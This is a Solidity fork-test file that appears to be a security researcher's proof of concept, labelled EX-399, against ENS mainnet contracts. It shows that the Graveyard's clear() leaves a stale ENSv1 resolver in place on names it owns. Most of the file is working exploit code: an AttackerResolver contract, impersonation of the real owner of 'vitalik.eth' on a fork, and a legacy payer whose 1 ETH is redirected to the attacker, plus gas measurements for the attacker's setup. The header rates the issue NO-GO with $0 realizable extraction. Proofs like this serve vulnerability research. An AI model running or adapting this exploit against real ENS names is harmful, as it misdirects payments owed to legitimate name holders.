// SPDX-License-Identifier: MIT
pragma solidity 0.8.25;

// EX-399 — ENS mainnet immutable Graveyard clear() leaves stale ENSv1 resolver on owned names.
// Chain: Ethereum mainnet (1). Fresh pin: 26740779 (2026-12-30T04:37:11Z).
// VERDICT: NO-GO (no protocol-held funds; requires victim legacy ENSv1 payer after multi-year
// reservation lapse; realizable extraction now $0). Deployed-code fork proof only.

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function prank(address msgSender) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
    function warp(uint256 newTimestamp) external;
    function deal(address who, uint256 newBalance) external;
    function assume(bool condition) external;
}

interface IENSRegistry {
    function owner(bytes32 node) external view returns (address);
    function resolver(bytes32 node) external view returns (address);
    function setResolver(bytes32 node, address resolver) external;
    function setOwner(bytes32 node, address owner) external;
}

interface IBaseRegistrar {
    function ownerOf(uint256 tokenId) external view returns (address);
    function nameExpires(uint256 tokenId) external view returns (uint256);
    function available(uint256 tokenId) external view returns (bool);
}

interface IGraveyard {
    function clear(bytes[] calldata names) external;
    function NAME_WRAPPER() external view returns (address);
    function isContractNamer(address) external view returns (bool);
}

interface IETHRegistry {
    function getStatus(uint256 anyId) external view returns (uint8);
    function getExpiry(uint256 anyId) external view returns (uint64);
    function getOwner(uint256 anyId) external view returns (address);
    function getResolver(string calldata label) external view returns (address);
    function getSubregistry(string calldata label) external view returns (address);
    function findOwner(string calldata label) external view returns (address);
    function renew(uint256 anyId, uint64 newExpiry) external;
}

interface IETHRegistrar {
    function MIN_COMMITMENT_AGE() external view returns (uint64);
    function GRACE_PERIOD() external view returns (uint64);
    function makeCommitment(
        string calldata label,
        address owner,
        bytes32 secret,
        address subregistry,
        address resolver,
        uint64 duration,
        bytes32 referrer
    ) external view returns (bytes32);
    function commit(bytes32 commitment) external;
    function getRegisterPrice(
        string calldata label,
        uint64 duration,
        address paymentToken
    ) external view returns (uint256 base, uint256 premium);
    function register(
        string calldata label,
        address owner,
        bytes32 secret,
        address subregistry,
        address resolver,
        uint64 duration,
        address paymentToken,
        bytes32 referrer
    ) external returns (uint256 tokenId);
}

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
}

interface IAddrResolver {
    function addr(bytes32 node) external view returns (address);
}

interface IUniversalResolver {
    function resolve(bytes calldata name, bytes calldata data) external view returns (bytes memory result, address resolver);
}

struct Grant {
    address account;
    uint256 roleBitmap;
}

interface IPermissionedResolver {
    function initialize(Grant[] calldata grants, bytes[] calldata calls) external;
    function setAddress(bytes calldata name, uint256 coinType, bytes calldata addressBytes) external;
}

interface IVerifiableFactory {
    function deployProxy(address implementation, uint256 salt, bytes calldata data) external returns (address proxy);
}

interface IOracle {
    function getBasePrice(string calldata label, uint64 duration) external view returns (uint256);
}

contract AttackerResolver {
    address public immutable attacker;
    constructor(address attacker_) { attacker = attacker_; }
    function addr(bytes32) external view returns (address) { return attacker; }
    function supportsInterface(bytes4) external pure returns (bool) { return true; }
}

contract LegacyPayer {
    IENSRegistry public immutable ens;
    constructor(IENSRegistry ens_) { ens = ens_; }
    function pay(bytes32 node) external {
        address resolver = ens.resolver(node);
        address payable to = payable(IAddrResolver(resolver).addr(node));
        (bool ok,) = to.call{value: address(this).balance}("");
        require(ok, "payment failed");
    }
}

contract Ex399ForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    uint256 constant PIN = 26740779;

    IENSRegistry constant ENS = IENSRegistry(0x00000000000C2E074eC69A0dFb2997BA6C7d2e1e);
    IBaseRegistrar constant BASE = IBaseRegistrar(0x57f1887a8BF19b14fC0dF6Fd9B2acc9Af147eA85);
    IGraveyard constant GRAVEYARD = IGraveyard(0xDa021A2C1C2F99574D861Ef8c6fA745851BEB7F6);
    IETHRegistry constant ETH_REGISTRY = IETHRegistry(0xf60aba43E1f7F3DAB1186Ff03B561401C9Df85E2);
    IETHRegistrar constant REGISTRAR = IETHRegistrar(0xD6D8369e55c94Ae8AFA714E6cF7AB5bE54D5CC81);
    IUniversalResolver constant UNIVERSAL_RESOLVER = IUniversalResolver(0xeEeEEEeE14D718C2B47D9923Deab1335E144EeEe);
    IVerifiableFactory constant FACTORY = IVerifiableFactory(0x77510ba162dfeA3d8989E3f0928a691B345730D2);
    address constant PERMISSIONED_RESOLVER_IMPL = 0x565b0F456a04Ac9b48758190e90030623Cff57C5;
    IERC20 constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IOracle constant ORACLE = IOracle(0x76F29609A363a8A1a2a6abe2e859C0F8916Af469);
    address constant USDC_WHALE = 0xF977814e90dA44bFA03b6295A0616a897441aceC;

    address constant ATTACKER = address(0xA11cE00000000000000000000000000000000005);
    address constant VICTIM = address(0xB0B0000000000000000000000000000000000006);
    string constant LABEL = "vitalik";
    uint256 constant ALL_ROLES = 0x1111111111111111111111111111111111111111111111111111111111111111;

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function setUp() public {
        vm.createSelectFork(vm.envOr("RPC_URL", string("https://gateway.tenderly.co/public/mainnet")), PIN);
    }

    function _labelId(string memory label) internal pure returns (uint256) {
        return uint256(keccak256(bytes(label)));
    }

    function _ethNode() internal pure returns (bytes32) {
        return keccak256(abi.encodePacked(bytes32(0), keccak256(bytes("eth"))));
    }

    function _nameNode(string memory label) internal pure returns (bytes32) {
        return keccak256(abi.encodePacked(_ethNode(), keccak256(bytes(label))));
    }

    function _dnsName(string memory label) internal pure returns (bytes memory) {
        bytes memory l = bytes(label);
        return abi.encodePacked(uint8(l.length), l, uint8(3), bytes("eth"), uint8(0));
    }

    function test_exploit_graveyard_stale_resolver_spoof_at_fresh_pin() public {
        bytes32 node = _nameNode(LABEL);
        uint256 labelId = _labelId(LABEL);
        bytes memory dnsName = _dnsName(LABEL);

        address v1Owner = ENS.owner(node);
        require(v1Owner != address(0), "v1 owner missing");
        require(v1Owner != address(GRAVEYARD), "v1 already graveyard");
        uint256 v1Expiry = BASE.nameExpires(labelId);
        require(v1Expiry > block.timestamp, "v1 name expired");
        require(ETH_REGISTRY.getStatus(labelId) == 1, "v2 status not RESERVED");
        uint64 v2Expiry = ETH_REGISTRY.getExpiry(labelId);
        require(v2Expiry > uint64(v1Expiry), "v2 reservation missing bonus");
        emit log_named_uint("pinnedBlock", PIN);
        emit log_named_uint("v1Expiry", v1Expiry);
        emit log_named_uint("v2Expiry", v2Expiry);

        AttackerResolver attackerResolver = new AttackerResolver(ATTACKER);
        vm.startPrank(v1Owner);
        ENS.setResolver(node, address(attackerResolver));
        ENS.setOwner(node, address(GRAVEYARD));
        vm.stopPrank();
        require(ENS.owner(node) == address(GRAVEYARD), "graveyard not owner");
        require(ENS.resolver(node) == address(attackerResolver), "attacker resolver not set");

        bytes[] memory names = new bytes[](1);
        names[0] = dnsName;
        GRAVEYARD.clear(names);
        require(ENS.owner(node) == address(GRAVEYARD), "owner changed");
        require(ENS.resolver(node) == address(attackerResolver), "resolver was cleared (bug not present)");

        vm.warp(uint256(v2Expiry) + 365 days);
        emit log_named_uint("warpedTimestamp", block.timestamp);

        Grant[] memory grants = new Grant[](1);
        grants[0] = Grant(VICTIM, ALL_ROLES);
        bytes[] memory calls = new bytes[](0);
        bytes memory initData = abi.encodeWithSelector(IPermissionedResolver.initialize.selector, grants, calls);
        address victimResolver = FACTORY.deployProxy(PERMISSIONED_RESOLVER_IMPL, 0x5151, initData);
        vm.prank(VICTIM);
        IPermissionedResolver(victimResolver).setAddress(dnsName, 60, abi.encodePacked(VICTIM));

        uint256 price;
        {
            (uint256 base, uint256 premium) = REGISTRAR.getRegisterPrice(LABEL, 365 days, address(USDC));
            price = base + premium;
        }
        require(price > 0 && price < 50e6, "unexpected price");
        vm.prank(USDC_WHALE);
        require(USDC.transfer(VICTIM, 50e6), "fund victim");

        bytes32 secret = keccak256("graveyard-poc-secret");
        bytes32 commitment = REGISTRAR.makeCommitment(
            LABEL, VICTIM, secret, address(0), victimResolver, 365 days, bytes32(0)
        );
        vm.startPrank(VICTIM);
        REGISTRAR.commit(commitment);
        vm.warp(block.timestamp + REGISTRAR.MIN_COMMITMENT_AGE() + 1);
        USDC.approve(address(REGISTRAR), price);
        uint256 tokenId = REGISTRAR.register(
            LABEL, VICTIM, secret, address(0), victimResolver, 365 days, address(USDC), bytes32(0)
        );
        vm.stopPrank();
        require(tokenId != 0, "not registered");
        require(ETH_REGISTRY.findOwner(LABEL) == VICTIM, "v2 owner is not victim");
        require(ETH_REGISTRY.getResolver(LABEL) == victimResolver, "v2 resolver mismatch");

        (bytes memory result,) = UNIVERSAL_RESOLVER.resolve(
            dnsName,
            abi.encodeWithSelector(IAddrResolver.addr.selector, node)
        );
        address canonicalAddr = abi.decode(result, (address));
        require(canonicalAddr == VICTIM, "canonical v2 resolution failed");

        require(ENS.resolver(node) == address(attackerResolver), "v1 resolver changed");
        require(attackerResolver.addr(node) == ATTACKER, "attacker addr mismatch");

        LegacyPayer payer = new LegacyPayer(ENS);
        vm.deal(address(payer), 1 ether);
        uint256 attackerBefore = ATTACKER.balance;
        uint256 victimBefore = VICTIM.balance;
        payer.pay(node);
        require(ATTACKER.balance == attackerBefore + 1 ether, "legacy payment did not reach attacker");
        require(VICTIM.balance == victimBefore, "victim received payment unexpectedly");

        require(ENS.owner(node) == address(GRAVEYARD), "final owner not graveyard");
        require(ENS.resolver(node) != address(0), "final resolver zero");
        emit log_named_uint("victimRegisterPriceUsd6", price);
    }

    function test_attacker_setup_gas_and_stale_resolver() public {
        bytes32 node = _nameNode(LABEL);
        bytes memory dnsName = _dnsName(LABEL);
        address v1Owner = ENS.owner(node);
        require(v1Owner != address(0) && v1Owner != address(GRAVEYARD), "name precondition changed");

        uint256 g0 = gasleft();
        AttackerResolver ar = new AttackerResolver(ATTACKER);
        uint256 gDeploy = g0 - gasleft();

        vm.startPrank(v1Owner);
        g0 = gasleft();
        ENS.setResolver(node, address(ar));
        uint256 gSetResolver = g0 - gasleft();
        g0 = gasleft();
        ENS.setOwner(node, address(GRAVEYARD));
        uint256 gSetOwner = g0 - gasleft();
        vm.stopPrank();

        uint256 g1 = gasleft();
        bytes[] memory names = new bytes[](1);
        names[0] = dnsName;
        GRAVEYARD.clear(names);
        uint256 gClear = g1 - gasleft();
        require(ENS.resolver(node) == address(ar), "resolver cleared");
        require(ENS.owner(node) == address(GRAVEYARD), "owner changed");
        emit log_named_uint("gasDeployResolver", gDeploy);
        emit log_named_uint("gasSetResolver", gSetResolver);
        emit log_named_uint("gasSetOwner", gSetOwner);
        emit log_named_uint("gasClear", gClear);
        emit log_named_uint("gasSetupTotalApprox", gDeploy + gSetResolver + gSetOwner + gClear);
        emit log_named_address("graveyard", address(GRAVEYARD));
        emit log_named_address("staleResolver", ENS.resolver(node));
    }

    function testFuzz_deployedOraclePriceBounds(uint8 len, uint64 duration) public {
        len = uint8(3 + (uint256(len) % 60));
        duration = uint64(uint256(duration) % (10 * 365 days + 1));
        vm.assume(duration >= 28 days);
        bytes memory chars = new bytes(len);
        for (uint256 i; i < len; ++i) {
            chars[i] = bytes1(uint8(97 + ((i + len) % 26)));
        }
        string memory label = string(chars);
        uint256 basePrice = ORACLE.getBasePrice(label, duration);
        require(basePrice > 0, "base price zero");
    }
}
